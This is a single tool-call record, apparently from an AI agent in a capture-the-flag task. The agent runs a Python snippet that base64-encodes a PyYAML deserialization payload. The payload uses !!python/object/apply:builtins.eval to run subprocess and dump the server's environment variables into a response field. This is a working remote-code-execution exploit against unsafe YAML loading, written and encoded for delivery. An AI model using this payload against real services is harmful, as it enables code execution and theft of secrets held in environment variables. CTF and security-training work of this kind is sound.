# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"python3 - \u003c\u003c'EOF'\nimport base64\np = \"!!python/object/apply:builtins.eval\\n- |\\n  [{'name':'FLAGENV','url':__import__('subprocess').check_output(['env']).decode()}]\\n\"\nprint(base64.b64encode(p.encode()).decode())\nEOF"},"identifier":"gen_eval_payload"}
```

